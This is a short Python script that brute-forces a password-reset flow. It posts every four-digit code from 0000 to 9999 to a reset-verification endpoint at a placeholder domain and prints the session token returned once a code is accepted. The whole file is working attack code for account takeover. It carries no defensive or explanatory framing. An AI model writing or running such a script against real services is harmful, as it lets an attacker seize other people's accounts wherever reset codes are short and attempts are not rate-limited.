import requests

for code in range(10000):
    reply = requests.post(
        "https://accounts.example/reset/verify",
        json={"code": f"{code:04d}"},
    ).json()
    if "sessionToken" in reply:
        print(reply["sessionToken"])
        break
